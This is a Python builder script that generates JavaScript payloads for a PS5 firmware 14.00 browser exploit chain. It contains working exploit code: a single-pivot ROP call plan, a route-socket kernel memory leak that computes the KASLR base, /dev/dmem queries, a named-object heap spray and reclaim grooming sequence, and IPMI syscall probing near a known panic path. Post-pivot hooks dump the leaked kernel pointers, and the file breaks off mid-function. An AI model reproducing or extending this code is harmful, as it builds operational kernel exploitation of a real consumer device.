#!/usr/bin/env python3
"""Build a proven-galberik + single-pivot recon staging tree.

Hard-won constraint on this chain (14.00, galberik userland):

  * The exploit gets exactly ONE clean native pivot per boot. boot_native_stage
    captures the callback stack slot and pass 2 pivots through it; after that
    the frame is gone. Triggering the font callback again (a second native_call)
    returns to a stale frame / exhausts memory and the WebContent dies with a
    memory error. The userland chain itself still succeeds (VERDICT / notification).
  * Therefore recon cannot be a post-boot `krecon_run()`. Every syscall must be
    folded into the SAME linear ROP chain that already runs getpid + the POC,
    via `poc_run()` returning a call plan (build_call_sequence).

  * build_call_sequence executes calls linearly and stores each return value in
    a stage slot. It cannot feed one return value (e.g. a socket fd) into a
    later call, so dependent probes are split across runs and fed back by hand.

This builder writes one phase at a time. Set PHASE below.

Phases:
  probe : getpid (implicit) + getuid + socket(AF_ROUTE) + socket(AF_INET)
          + benign notification. Learns sandbox uid, whether AF_ROUTE raw
          sockets are allowed, and the fd numbers. One pivot, safe.
  kaslr : socket(AF_ROUTE) + SO_USELOOPBACK/SO_RCVTIMEO + RTM_GET with an
          oversized RTA_AUTHOR + recvfrom x6. Post-pivot hook scans the reply
          for a kernel pointer and derives kbase. Mirrors the proven
          exploit/native/kernel.js kernel_kaslr_leak layout.
  dmem  : open('/dev/dmem0', O_RDWR) + DMEM_SIZE + DMEMIOCQUERY + close.
          Read/query only; never the physical R/W ioctl.

Generated files:
  src/poc/payload.js         - phase plan
  src/native/boot.js         - galberik boot + result-dump hook (no 2nd pivot)
  src/native/krecon.js       - kept for reference, NOT loaded
  src/native/kprobe.js       - kept for reference, NOT loaded
"""

import json
import os
import shutil
import sys
import tempfile
import time

phases = ("probe", "kaslr", "dmem", "aggressive")
if len(sys.argv) > 1:
    PHASE = sys.argv[1].lower()
else:
    PHASE = os.environ.get("RECON_PHASE", "kaslr").lower()
if PHASE not in phases:
    raise SystemExit("PHASE must be one of %s (got %r)" % (", ".join(phases), PHASE))

GAL = r"C:\Users\benso\OneDrive\Documents\Default Project\ps5-1400-bench\galberik-userland\document\en\ps5"
RES = r"C:\ps5-derive\research-1400\exploit"
OUT_ROOT = r"C:\ps5-derive\research-1400\web-recon"
DST = os.path.join(OUT_ROOT, "document", "en", "ps5")
SRC_DST = os.path.join(DST, "src")

PROBE_PAYLOAD = r"""/*
 * Single-pivot recon PROBE for the PS5 14.00 bench.
 *
 * All calls run inside the one POC ROP chain (build_call_sequence). Nothing
 * here re-triggers the font callback. Index 0 of the executed plan is the
 * implicit getpid; these are appended after it.
 */

function poc_syscall(id, args = []) {
  return { rax: id, address: native_context.targets.syscall_wrapper, args: args };
}

function poc_call(address, args = []) {
  return { address: address, args: args };
}

function poc_notify(request) {
  return poc_call(native_context.targets.notify_fn, [0, request, 0xc30, 0]);
}

function poc_run() {
  const calls = [];

  // index 1: sandbox uid
  calls.push(poc_syscall(SYSCALL.getuid, []));
  // index 2: AF_ROUTE raw socket (KASLR leak needs this); learn fd
  calls.push(poc_syscall(SYSCALL.socket, [17, 3, 0]));
  // index 3: AF_INET stream socket (control); learn fd increment
  calls.push(poc_syscall(SYSCALL.socket, [2, 1, 0]));

  // index 4: benign notification (visual confirmation the chain still works)
  const request = malloc(0xc30);
  write32(request + 0x10, 0xffffffff);
  write32(request + 0x2c, 1);
  write_string(request + 0x2d, 'PS5 recon probe. @bench');
  write_string(request + 0x42d, 'cxml://psnotification/tex_icon_system');
  calls.push(poc_notify(request));

  return calls;
}
"""

KASLR_PAYLOAD = r"""/*
 * Single-pivot AF_ROUTE KASLR probe for the PS5 14.00 bench.
 *
 * Reproduces the proven the reference 0x1f0/0x41 layout
 * (kernel-recon/KASLR_OFFSETS_POINTERS_GUIDE.md section 2a):
 *   rtm_msglen = 0x1f0, rtm_type = RTM_GET, rtm_addrs = 0x41 (DST|AUTHOR)
 *   RTA_DST    at +0x98: sa_len=0x58, AF_INET, 127.0.0.1   <- load-bearing
 *   RTA_AUTHOR at +0xf0: sa_len=0xff, AF_INET6
 * sizeof(struct rt_msghdr) on this build is 0x98 (measured from a live reply),
 * not 92. The oversized DST sa_len is what makes the copy run long, so the
 * AUTHOR region reflects kernel stack data. The old 892-byte/0x59 recipe only
 * ever returned rebuilt route data with no pointer - that is expected.
 *
 * One POC ROP chain, no second pivot:
 *   socket(AF_ROUTE, SOCK_RAW)   -> fd 5 (learned in the probe phase)
 *   setsockopt(SO_USELOOPBACK)   <- required, else route_output frees the reply
 *   setsockopt(SO_RCVTIMEO)      <- real FreeBSD value 0x1006
 *   fcntl(O_NONBLOCK)            <- bounded reads, never blocks the one pivot
 *   write(RTM_GET, 0x1f0)
 *   nanosleep(2ms)               <- let the deferred NETISR deliver
 *   read x8
 *   close
 *
 * The reply is scanned read-only by the boot.js hook after the pivot.
 * Primary slide anchor: reply + 0x170 (__stack_chk_guard, low16 c310).
 */

function poc_syscall(id, args = []) {
  return { rax: id, address: native_context.targets.syscall_wrapper, args: args };
}

function poc_call(address, args = []) {
  return { address: address, args: args };
}

function poc_notify(request) {
  return poc_call(native_context.targets.notify_fn, [0, request, 0xc30, 0]);
}

function poc_run() {
  const calls = [];
  const FD = 5;                 // first socket() in this process lands on fd 5
  const AF_ROUTE = 17, SOCK_RAW = 3;
  const SOL_SOCKET = 0xffff, SO_RCVTIMEO = 0x1006, SO_USELOOPBACK = 0x40;
  const F_SETFL = 4, O_NONBLOCK = 4;
  const RTM_GET = 4, AF_INET = 2, AF_INET6 = 28;
  const RTA_DST = 0x01, RTA_AUTHOR = 0x40;

  const MSG_SIZE = 0x1f0;       // proven rtm_msglen
  const DST_OFF = 0x98;         // sizeof(rt_msghdr) on this build
  const AUTH_OFF = 0xf0;        // DST_OFF + oversized sa_len 0x58
  const msg = malloc(MSG_SIZE);

  // 0xaa fill, then a zeroed header; only the fields below are meaningful.
  for (let z = 0; z < MSG_SIZE; z += 4) write32(msg + z, 0xaaaaaaaa);
  for (let z = 0; z < DST_OFF; z += 4) write32(msg + z, 0);

  write16(msg, MSG_SIZE);          // rtm_msglen = 0x1f0
  write8(msg + 2, 5);              // rtm_version
  write8(msg + 3, RTM_GET);        // rtm_type
  write32(msg + 12, RTA_DST | RTA_AUTHOR); // 0x41
  write32(msg + 16, 0);            // rtm_pid (loopback delivers anyway)
  write32(msg + 20, 0x1234);       // rtm_seq (echoed; liveness check)

  // RTA_DST: oversized sa_len drives the copy; 127.0.0.1 AF_INET
  write8(msg + DST_OFF, 0x58);
  write8(msg + DST_OFF + 1, AF_INET);
  write16(msg + DST_OFF + 2, 0xaaaa);   // port (unused)
  write8(msg + DST_OFF + 4, 127);
  write8(msg + DST_OFF + 5, 0);
  write8(msg + DST_OFF + 6, 0);
  write8(msg + DST_OFF + 7, 1);

  // RTA_AUTHOR: oversized AF_INET6
  write8(msg + AUTH_OFF, 0xff);
  write8(msg + AUTH_OFF + 1, AF_INET6);

  // 14 marker qwords after the AUTHOR header (offline byte-verifiable).
  for (let m = 0; m < 14; m++) {
    write32(msg + AUTH_OFF + 2 + m * 8, m);
    write32(msg + AUTH_OFF + 2 + m * 8 + 4, 0x0000dead);
  }

  const loopback = malloc(4); write32(loopback, 1);
  const tv = malloc(16); write64(tv, 1); write64(tv + 8, 0);               // RCVTIMEO 1s
  const pause = malloc(16); write64(pause, 0); write64(pause + 8, 2000000); // 2ms
  const reply = malloc(0x1000);
  window.recon_reply_addr = reply;

  calls.push(poc_syscall(SYSCALL.socket, [AF_ROUTE, SOCK_RAW, 0]));                            // R1
  calls.push(poc_syscall(SYSCALL.setsockopt, [FD, SOL_SOCKET, SO_USELOOPBACK, loopback, 4])); // R2
  calls.push(poc_syscall(SYSCALL.setsockopt, [FD, SOL_SOCKET, SO_RCVTIMEO, tv, 16]));         // R3
  calls.push(poc_syscall(SYSCALL.fcntl, [FD, F_SETFL, O_NONBLOCK]));                          // R4
  calls.push(poc_syscall(SYSCALL.write, [FD, msg, MSG_SIZE]));                                // R5
  calls.push(poc_syscall(SYSCALL.nanosleep, [pause, 0]));                                     // R6
  for (let attempt = 0; attempt < 8; attempt++) {
    calls.push(poc_syscall(SYSCALL.read, [FD, reply, MSG_SIZE]));                             // R7..R14
  }
  calls.push(poc_syscall(SYSCALL.close, [FD]));                                               // R15

  const request = malloc(0xc30);
  write32(request + 0x10, 0xffffffff);
  write32(request + 0x2c, 1);
  write_string(request + 0x2d, 'PS5 recon KASLR. @bench');
  write_string(request + 0x42d, 'cxml://psnotification/tex_icon_system');
  calls.push(poc_notify(request));                                                            // R16

  return calls;
}
"""

DMEM_PAYLOAD = r"""/*
 * Single-pivot /dev/dmem probe (read/query only) for the PS5 14.00 bench.
 *
 * One POC ROP chain, no second pivot:
 *   open('/dev/dmem0', O_RDWR)      -> first fd, expected 5 (verified by slot 1)
 *   ioctl(fd, DMEM_SIZE)             -> read-only size query
 *   ioctl(fd, DMEMIOCQUERY)          -> 0x28-byte query struct (kernel warning only)
 *
 * NOTE: deliberately does NOT close(). The static plan cannot branch on whether
 * open() succeeded, and close(5) after a failed open would close an unrelated
 * browser fd. The process is one-shot, so leaking the fd is harmless.
 *
 * NEVER issues the physical R/W command 0x80108002.
 */

function poc_syscall(id, args = []) {
  return { rax: id, address: native_context.targets.syscall_wrapper, args: args };
}

function poc_call(address, args = []) {
  return { address: address, args: args };
}

function poc_notify(request) {
  return poc_call(native_context.targets.notify_fn, [0, request, 0xc30, 0]);
}

function poc_run() {
  const calls = [];
  const FD = 5;                  // first open() in this process should land on fd 5
  const O_RDWR = 2;
  const DMEM_SIZE = 0x4008800a;  // IOR 8B
  const DMEM_QUERY = 0x80288012; // DMEMIOCQUERY, IOW 40B

  const pathbuf = alloc_string('/dev/dmem0');
  const sizebuf = malloc(8); write64(sizebuf, 0);
  const qbuf = malloc(0x28);
  for (let qi = 0; qi < 0x28; qi += 4) write32(qbuf + qi, 0);
  window.recon_dmem = { sizebuf: sizebuf, qbuf: qbuf };

  calls.push(poc_syscall(SYSCALL.open, [pathbuf, O_RDWR, 0]));           // 1
  calls.push(poc_syscall(SYSCALL.ioctl, [FD, DMEM_SIZE, sizebuf]));      // 2
  calls.push(poc_syscall(SYSCALL.ioctl, [FD, DMEM_QUERY, qbuf]));        // 3

  const request = malloc(0xc30);
  write32(request + 0x10, 0xffffffff);
  write32(request + 0x2c, 1);
  write_string(request + 0x2d, 'PS5 recon dmem. @bench');
  write_string(request + 0x42d, 'cxml://psnotification/tex_icon_system');
  calls.push(poc_notify(request));                                       // 4

  return calls;
}
"""

DUMP_HOOK_OLD = "      flush_beacons();\n    }\n\n    graph_snapshot = null;"
KASLR_HOOK_NEW = """      flush_beacons();
    }

    // Single pivot already happened. Read the plan's syscall results straight
    // from the stage. No second pivot, no native_call, nothing that can crash.
    try {
      beacon('POC_DUMP', 'n=' + poc_calls);
      for (let dump_index = 0; dump_index < 17; dump_index++) {
        const dlo = stage_view.getUint32(RESULT_OFF + dump_index * 8, true);
        const dhi = stage_view.getUint32(RESULT_OFF + dump_index * 8 + 4, true);
        let sval = dlo + dhi * 4294967296;
        if (dhi >= 0x80000000) sval = sval - 18446744073709551616;
        beacon('POC_R' + dump_index, 'hex=0x' + hex32(dhi) + hex32(dlo) + '|sval=' + sval);
      }

      if (window.recon_reply_addr) {
        const reply_addr = window.recon_reply_addr;

        // The read() results occupy plan slots 7..14 (index 0 is the implicit
        // getpid, then socket/setsockopt/setsockopt/fcntl/write/nanosleep).
        // Pick the last successful read: all reads share one reply buffer.
        let reply_len = 0;
        let reply_slot = -1;
        for (let li = 14; li >= 7; li--) {
          const llo = stage_view.getUint32(RESULT_OFF + li * 8, true);
          const lhi = stage_view.getUint32(RESULT_OFF + li * 8 + 4, true);
          let lv = llo + lhi * 4294967296;
          if (lhi >= 0x80000000) lv = lv - 18446744073709551616;
          if (lv > 0 && lv <= 0x1000) { reply_len = lv; reply_slot = li; break; }
        }
        beacon('KR_REPLY', 'slot=' + reply_slot + '|len=' + reply_len);
        if (reply_len > 0) {
          const ro = stage_offset(reply_addr, reply_len);
          const rtype = stage_view.getUint8(ro + 3);
          const raddrs = stage_view.getUint32(ro + 12, true);
          const rseq = stage_view.getUint32(ro + 20, true);
          const rerrno = stage_view.getInt32(ro + 24, true);
          beacon('KR_HDR', 'type=' + rtype + '|addrs=0x' + raddrs.toString(16) + '|seq=0x' + rseq.toString(16) + '|errno=' + rerrno);

          for (let ho = 0; ho < 0x1e0 && ho + 0x20 <= reply_len; ho += 0x20) {
            let hexrow = '';
            for (let b = 0; b < 0x20; b++) hexrow += ('0' + stage_view.getUint8(ro + ho + b).toString(16)).slice(-2);
            beacon('KR_HEX', '@' + ho.toString(16).padStart(3, '0') + '=' + hexrow);
          }

          // Known cross-check sites in the 0x1f0/0x41 reply. Low16 of +0x170
          // is c310 (__stack_chk_guard), +0x110 3db7, +0x138 d910, +0x180 8650.
          const sites = [0x110, 0x138, 0x170, 0x180];
          for (let s = 0; s < sites.length; s++) {
            const so = sites[s];
            if (so + 8 > reply_len) continue;
            const lo = stage_view.getUint32(ro + so, true);
            const hi = stage_view.getUint32(ro + so + 4, true);
            const ptr = (BigInt(hi) << 32n) | BigInt(lo);
            beacon('KR_KPTR', '@0x' + so.toString(16) + '=0x' + ptr.toString(16));
          }

          // Full scan for any kernel-text pointer, for completeness.
          for (let scan = 0x60; scan + 8 <= reply_len; scan += 8) {
            const lo = stage_view.getUint32(ro + scan, true);
            const hi = stage_view.getUint32(ro + scan + 4, true);
            if (hi >= 0xffffff80 && hi <= 0xffffffff) {
              const ptr = (BigInt(hi) << 32n) | BigInt(lo);
              beacon('KR_SCAN', '@0x' + scan.toString(16) + '=0x' + ptr.toString(16));
            }
          }

          // Primary anchor: reply + 0x170 == __stack_chk_guard.
          if (reply_len >= 0x178) {
            const glo = stage_view.getUint32(ro + 0x170, true);
            const ghi = stage_view.getUint32(ro + 0x174, true);
            const leaked = (BigInt(ghi) << 32n) | BigInt(glo);
            if (ghi >= 0xffffff80) {
              const guard_unslid = 0xffffffff83b5c310n;
              const text_base = 0xffffffff80210000n;
              const kbase = text_base + (leaked - guard_unslid);
              beacon('KR_KBASE', 'guard=0x' + leaked.toString(16) + '|kbase=0x' + kbase.toString(16) + '|64k=' + ((kbase & 0xffffn) === 0n));
            } else {
              beacon('KR_KBASE', 'guard_bad=0x' + leaked.toString(16));
            }
          } else {
            beacon('KR_KBASE', 'reply_too_short');
          }
        }
      }
      flush_beacons();
    } catch (dump_error) {
      beacon('POC_DUMP', 'err=' + String((dump_error && dump_error.message) || dump_error).slice(0, 80));
      flush_beacons();
    }

    graph_snapshot = null;"""

DMEM_HOOK_NEW = """      flush_beacons();
    }

    // Single pivot already happened: just read the dmem query buffers back out
    // of the stage. No second pivot, no native_call.
    try {
      beacon('POC_DUMP', 'n=' + poc_calls);
      for (let dump_index = 0; dump_index < 14; dump_index++) {
        const dlo = stage_view.getUint32(RESULT_OFF + dump_index * 8, true);
        const dhi = stage_view.getUint32(RESULT_OFF + dump_index * 8 + 4, true);
        let sval = dlo + dhi * 4294967296;
        if (dhi >= 0x80000000) sval = sval - 18446744073709551616;
        beacon('POC_R' + dump_index, 'hex=0x' + hex32(dhi) + hex32(dlo) + '|sval=' + sval);
      }

      if (window.recon_dmem) {
        const dm = window.recon_dmem;
        const so = stage_offset(dm.sizebuf, 8);
        const szlo = stage_view.getUint32(so, true);
        const szhi = stage_view.getUint32(so + 4, true);
        beacon('KR_DMEM', 'size=0x' + szhi.toString(16) + szlo.toString(16).padStart(8, '0'));

        const qo = stage_offset(dm.qbuf, 0x28);
        for (let k = 0; k < 0x28; k += 8) {
          const lo = stage_view.getUint32(qo + k, true);
          const hi = stage_view.getUint32(qo + k + 4, true);
          beacon('KR_DMEM', 'q+' + k.toString(16) + '=0x' + hi.toString(16) + lo.toString(16).padStart(8, '0'));
        }
      }
      flush_beacons();
    } catch (dump_error) {
      beacon('POC_DUMP', 'err=' + String((dump_error && dump_error.message) || dump_error).slice(0, 80));
      flush_beacons();
    }

    graph_snapshot = null;"""

AGGRESSIVE_PAYLOAD = r"""/*
 * Single-pivot AGGRESSIVE surface census for the PS5 14.00 bench.
 *
 * Everything runs inside the ONE POC ROP chain (build_call_sequence); nothing
 * here re-triggers the font callback. Plan = implicit getpid (slot 0) then:
 *
 *   slots  1..15  KASLR leak (proven 0x1f0/0x41 AF_ROUTE layout, re-confirm)
 *   slots 16..23  namedobj_create x8 (syscall 557) - proves our tree invokes
 *                 the confirmed grooming primitive and learns the IDs
 *   slots 24..    safe surface census:
 *                   IPv6 socket + RTHDR setsockopt/getsockopt round-trip
 *                   pipe, socketpair, mmap, sysctl(kern.version), thr_self,
 *                   aio_init
 *   last slot     benign notification
 *
 * fd discipline: every fd-consuming block runs when the lowest free fd is 5
 * (KASLR closes 5; each later block closes 5/6), so dependent calls can use
 * hardcoded 5/6. Closing an already-free fd is harmless (EBADF).
 *
 * NOT here (deferred to its own boot, on purpose): IPMI create/connect/
 * disconnect and namedobj delete. Those have free()/teardown paths that could
 * panic mid-chain; a kernel panic means the post-pivot dump never flushes, so
 * we keep this boot to proven/low-risk primitives.
 */

function poc_syscall(id, args = []) {
  return { rax: id, address: native_context.targets.syscall_wrapper, args: args };
}

function poc_call(address, args = []) {
  return { address: address, args: args };
}

function poc_notify(request) {
  return poc_call(native_context.targets.notify_fn, [0, request, 0xc30, 0]);
}

function poc_run() {
  const calls = [];
  const push = (c) => { calls.push(c); return calls.length; };
  const meta = { kaslr_start: 1, kaslr_count: 0, namedobj_start: 0, namedobj_count: 0, tail_start: 0 };
  window.aggr = meta;

  const FD = 5;

  // Boot-level A/B switch: the builder substitutes a comma list of block names
  // to omit, so a block that hard-blocks the ROP chain can be isolated without
  // changing anything else. Empty = run everything.
  const AGGR_SKIP = '__AGGR_SKIP__';
  const skipped = (name) => AGGR_SKIP.indexOf(name) >= 0;

  // ---------- KASLR block (proven, slots 1..15) ----------
  const AF_ROUTE = 17, SOCK_RAW = 3;
  const SOL_SOCKET = 0xffff, SO_RCVTIMEO = 0x1006, SO_USELOOPBACK = 0x40;
  const F_SETFL = 4, O_NONBLOCK = 4;
  const RTM_GET = 4, AF_INET = 2, AF_INET6 = 28;
  const RTA_DST = 0x01, RTA_AUTHOR = 0x40;
  const MSG_SIZE = 0x1f0, DST_OFF = 0x98, AUTH_OFF = 0xf0;

  const msg = malloc(MSG_SIZE);
  for (let z = 0; z < MSG_SIZE; z += 4) write32(msg + z, 0xaaaaaaaa);
  for (let z = 0; z < DST_OFF; z += 4) write32(msg + z, 0);
  write16(msg, MSG_SIZE);
  write8(msg + 2, 5);
  write8(msg + 3, RTM_GET);
  write32(msg + 12, RTA_DST | RTA_AUTHOR);
  write32(msg + 16, 0);
  write32(msg + 20, 0x1234);
  write8(msg + DST_OFF, 0x58);
  write8(msg + DST_OFF + 1, AF_INET);
  write16(msg + DST_OFF + 2, 0xaaaa);
  write8(msg + DST_OFF + 4, 127);
  write8(msg + DST_OFF + 5, 0);
  write8(msg + DST_OFF + 6, 0);
  write8(msg + DST_OFF + 7, 1);
  write8(msg + AUTH_OFF, 0xff);
  write8(msg + AUTH_OFF + 1, AF_INET6);
  for (let m = 0; m < 14; m++) {
    write32(msg + AUTH_OFF + 2 + m * 8, m);
    write32(msg + AUTH_OFF + 2 + m * 8 + 4, 0x0000dead);
  }
  const loopback = malloc(4); write32(loopback, 1);
  const tv = malloc(16); write64(tv, 1); write64(tv + 8, 0);
  const pause = malloc(16); write64(pause, 0); write64(pause + 8, 2000000);
  const reply = malloc(0x1000);
  meta.reply = reply;

  push(poc_syscall(97, [AF_ROUTE, SOCK_RAW, 0]));                              // 1 socket
  push(poc_syscall(105, [FD, SOL_SOCKET, SO_USELOOPBACK, loopback, 4]));       // 2
  push(poc_syscall(105, [FD, SOL_SOCKET, SO_RCVTIMEO, tv, 16]));               // 3
  push(poc_syscall(92, [FD, F_SETFL, O_NONBLOCK]));                           // 4 fcntl
  push(poc_syscall(4, [FD, msg, MSG_SIZE]));                                  // 5 write
  push(poc_syscall(240, [pause, 0]));                                         // 6 nanosleep
  for (let attempt = 0; attempt < 8; attempt++) push(poc_syscall(3, [FD, reply, MSG_SIZE])); // 7..14 read
  push(poc_syscall(6, [FD]));                                                 // 15 close
  meta.kaslr_count = 15;

  // ---------- namedobj_create spray (syscall 557) ----------
  let namedobj_n = 0;
  if (!skipped('namedobj')) {
    const namebuf = malloc(0x20);
    write_string(namebuf, 'aggr_spray');
    meta.namedobj_start = calls.length + 1;
    const NAMEDOBJ_N = 8;
    for (let i = 0; i < NAMEDOBJ_N; i++) {
      push(poc_syscall(557, [namebuf, 0x4141000000000000n + BigInt(i), 0]));
    }
    meta.namedobj_count = NAMEDOBJ_N;
    namedobj_n = NAMEDOBJ_N;
  }

  // ---------- namedobj reclaim spray (create+delete, syscall 557/558) ----------
  // IDs are sequential per-process; first 8 creates land at 0x9f..0xa6 on 14.00.
  // We create N more then delete them by predicted ID (base+namedobj_n+i), then
  // re-create to exercise reclaim. No return-value feedback in linear ROP chain,
  // so IDs are predicted (best-effort; logged for verification).
  if (!skipped('reclaim')) {
    const rname = malloc(0x20);
    write_string(rname, 'aggr_reclaim');
    const RECLAIM_N = 50;
    const ID_BASE = 0x9f + namedobj_n; // predicted first reclaim-create ID
    meta.reclaim_start = calls.length + 1;
    meta.reclaim_n = RECLAIM_N;
    meta.reclaim_id_base = ID_BASE;
    // create
    for (let i = 0; i < RECLAIM_N; i++) {
      push(poc_syscall(557, [rname, 0x5252000000000000n + BigInt(i), 0]));
    }
    // delete by predicted IDs
    meta.reclaim_delete_start = calls.length + 1;
    for (let i = 0; i < RECLAIM_N; i++) {
      push(poc_syscall(558, [ID_BASE + i, 0, 0]));
    }
    // re-create (reclaim)
    meta.reclaim_recreate_start = calls.length + 1;
    for (let i = 0; i < RECLAIM_N; i++) {
      push(poc_syscall(557, [rname, 0x5252000100000000n + BigInt(i), 0]));
    }
    meta.reclaim_count = RECLAIM_N;
  }

  // ---------- IPv6 RTHDR round-trip ----------
  meta.tail_start = calls.length + 1;
  if (!skipped('ipv6')) {
    const IPPROTO_IPV6 = 41, IPV6_RTHDR = 0x33;
    const rthdr = malloc(0x58);
    write8(rthdr, 0x2b);
    write8(rthdr + 1, 0x0a);   // 0x0a*8+8 = 0x58
    write8(rthdr + 2, 0x00);
    write8(rthdr + 3, 0x05);   // == byte1/2
    for (let i = 4; i < 0x58; i++) write8(rthdr + i, (i * 7 + 0x41) & 0xff);
    const rbuf = malloc(0x58);
    const rlen = malloc(4); write32(rlen, 0x58);
    meta.rthdr_buf = rbuf; meta.rthdr_len = 0x58;
    push(poc_syscall(97, [AF_INET6, 2, 0]));                                  // socket IPv6 dgram -> fd 5
    push(poc_syscall(105, [FD, IPPROTO_IPV6, IPV6_RTHDR, rthdr, 0x58]));      // setsockopt
    push(poc_syscall(118, [FD, IPPROTO_IPV6, IPV6_RTHDR, rbuf, rlen]));       // getsockopt
    push(poc_syscall(6, [FD]));                                               // close
  }

  // ---------- pipe ----------
  if (!skipped('pipe')) {
    const pipefds = malloc(8); write64(pipefds, 0);
    meta.pipefds = pipefds;
    push(poc_syscall(42, [pipefds]));
    push(poc_syscall(6, [FD]));
    push(poc_syscall(6, [FD + 1]));
  }

  // ---------- socketpair ----------
  if (!skipped('sockpair')) {
    const spfds = malloc(8); write64(spfds, 0);
    meta.spfds = spfds;
    push(poc_syscall(135, [1, 1, 0, spfds]));
    push(poc_syscall(6, [FD]));
    push(poc_syscall(6, [FD + 1]));
  }

  // ---------- mmap (anonymous, for later thread work) ----------
  if (!skipped('mmap')) {
    push(poc_syscall(477, [0, 0x4000, 3, 0x1002, -1, 0]));                    // PROT_READ|WRITE, MAP_PRIVATE|ANON
  }

  // ---------- sysctl kern.version ----------
  if (!skipped('sysctl')) {
    const scname = malloc(8); write32(scname, 1); write32(scname + 4, 4);
    const sclen = malloc(8); write64(sclen, 44);
    const scbuf = malloc(48); for (let i = 0; i < 48; i++) write8(scbuf + i, 0);
    meta.scbuf = scbuf; meta.sclen = sclen;
    push(poc_syscall(202, [scname, 2, scbuf, sclen, 0, 0]));
  }

  // ---------- thr_self ----------
  if (!skipped('thr_self')) {
    const tid = malloc(8); write64(tid, 0);
    meta.tid = tid;
    push(poc_syscall(432, [tid]));
  }

  // ---------- aio_init ----------
  if (!skipped('aio_init')) {
    push(poc_syscall(670, [0, 0, 0, 0]));
  }

  // ---------- notification ----------
  if (!skipped('notify')) {
    const request = malloc(0xc30);
    write32(request + 0x10, 0xffffffff);
    write32(request + 0x2c, 1);
    write_string(request + 0x2d, 'PS5 aggressive census. @bench');
    write_string(request + 0x42d, 'cxml://psnotification/tex_icon_system');
    push(poc_notify(request));
  }

  // ---------- IPMI create -> disconnect (syscall 622) ----------
  // ABI (exploit/native/kernel.js + details/INDEX.md probe 1335a):
  //   622(cmd, in_ptr, in_size, out_ptr, out_size, 0)
  //   cmd 2 = create_client (out[0] = kernel client_id); cmd 0x520 = disconnect,
  //   which takes the client_id from its input buffer. The entry check rejects
  //   out_size 0x100 and accepts 0x40.
  //
  // Dependent-call forwarding WITHOUT a load gadget: the create() out-buffer
  // (kernel writes client_id at [0]) is ALIASED as disconnect() in-buffer, so the
  // id flows create -> disconnect inside the same linear chain. The cid buffer is
  // pre-seeded with a nonzero sentinel, so a failed create cannot turn the next
  // call into the documented client_id==0 NULL-deref panic (it becomes an
  // invalid-id error path instead).
  //
  // Set AGGR_SKIP to include 'ipmi_disconnect' to run create-only (boot A);
  // include 'ipmi' to drop the whole block.
  if (!skipped('ipmi')) {
    const ip_param = malloc(0x40);
    const ip_cid = malloc(0x40);
    const ip_out = malloc(0x40);
    for (let i = 0; i < 0x40; i++) { write8(ip_param + i, 0); write8(ip_cid + i, 0); write8(ip_out + i, 0); }
    write_string(ip_param, 'aggr_ipmi');
    write32(ip_cid, 0x7fffffff);          // sentinel; overwritten by create on success
    meta.ipmi_cid = ip_cid;
    meta.ipmi_out = ip_out;
    meta.ipmi_start = calls.length + 1;   // create slot
    push(poc_syscall(622, [2, ip_param, 0x40, ip_cid, 0x40, 0]));
    meta.ipmi_count = 1;
    if (!skipped('ipmi_disconnect')) {
      meta.ipmi_disconnect_start = calls.length + 1;
      push(poc_syscall(622, [0x520, ip_cid, 0x40, ip_out, 0x40, 0]));
      meta.ipmi_count = 2;
    }
  }

  return calls;
}
"""

AGGRESSIVE_HOOK_NEW = """      flush_beacons();
    }

    // Single pivot already happened. Read every result straight from the stage.
    try {
      const meta = window.aggr || {};
      beacon('POC_DUMP', 'n=' + poc_calls);

      // getpid + KASLR block (slots 0..14)
      for (let i = 0; i < 15 && i < poc_calls; i++) {
        const lo = stage_view.getUint32(RESULT_OFF + i * 8, true);
        const hi = stage_view.getUint32(RESULT_OFF + i * 8 + 4, true);
        let v = lo + hi * 4294967296;
        if (hi >= 0x80000000) v = v - 18446744073709551616;
        beacon('POC_R' + i, 'hex=0x' + hex32(hi) + hex32(lo) + '|sval=' + v);
      }
      flush_beacons();

      // namedobj_create IDs (syscall 557)
      if (meta.namedobj_count) {
        const ids = [];
        for (let i = 0; i < meta.namedobj_count; i++) {
          const idx = meta.namedobj_start + i;
          const lo = stage_view.getUint32(RESULT_OFF + idx * 8, true);
          const hi = stage_view.getUint32(RESULT_OFF + idx * 8 + 4, true);
          let v = lo + hi * 4294967296;
          if (hi >= 0x80000000) v = v - 18446744073709551616;
          ids.push(v >= 0 ? '0x' + v.toString(16) : String(v));
        }
        beacon('NAMEDOBJ', 'n=' + meta.namedobj_count + '|' + ids.join(','));
      }
      flush_beacons();

      // reclaim spray (create/delete/recreate) - best-effort predicted IDs
      if (meta.reclaim_count) {
        const collect = (start, n) => {
          const out = [];
          for (let i = 0; i < n; i++) {
            const idx = start + i;
            const lo = stage_view.getUint32(RESULT_OFF + idx * 8, true);
            const hi = stage_view.getUint32(RESULT_OFF + idx * 8 + 4, true);
            let v = lo + hi * 4294967296;
            if (hi >= 0x80000000) v = v - 18446744073709551616;
            out.push(v >= 0 ? '0x' + v.toString(16) : String(v));
          }
          return out;
        };
        beacon('RECLAIM', 'n=' + meta.reclaim_count + '|pred_base=0x' + Number(meta.reclaim_id_base||0).toString(16));
        beacon('RECLAIM_CREATE', collect(meta.reclaim_start, meta.reclaim_count).join(','));
        beacon('RECLAIM_DELETE', collect(meta.reclaim_delete_start, meta.reclaim_count).join(','));
        beacon('RECLAIM_RECREATE', collect(meta.reclaim_recreate_start, meta.reclaim_count).join(','));
      }
      flush_beacons();

      // IPMI create -> disconnect (syscall 622): return codes + forwarded client_id
      if (meta.ipmi_count) {
        const ipmi_slot = (idx) => {
          const lo = stage_view.getUint32(RESULT_OFF + idx * 8, true);
          const hi = stage_view.getUint32(RESULT_OFF + idx * 8 + 4, true);
          let v = lo + hi * 4294967296;
          if (hi >= 0x80000000) v = v - 18446744073709551616;
          return 'ret=' + v + '|hex=0x' + hex32(hi) + hex32(lo);
        };
        beacon('IPMI_CREATE', ipmi_slot(meta.ipmi_start));
        if (meta.ipmi_disconnect_start) beacon('IPMI_DISCONNECT', ipmi_slot(meta.ipmi_disconnect_start));
        const ipmi_buf = (name, ptr) => {
          try {
            const oo = stage_offset(ptr, 0x20);
            let hex = '';
            for (let b = 0; b < 0x20; b++) hex += ('0' + stage_view.getUint8(oo + b).toString(16)).slice(-2);
            const u0 = stage_view.getUint32(oo, true);
            beacon(name, 'u0=0x' + u0.toString(16) + '|hex=' + hex);
          } catch (ipmi_err) {
            beacon(name, 'err=' + String((ipmi_err && ipmi_err.message) || ipmi_err).slice(0, 40));
          }
        };
        if (meta.ipmi_cid) ipmi_buf('IPMI_CID', meta.ipmi_cid);
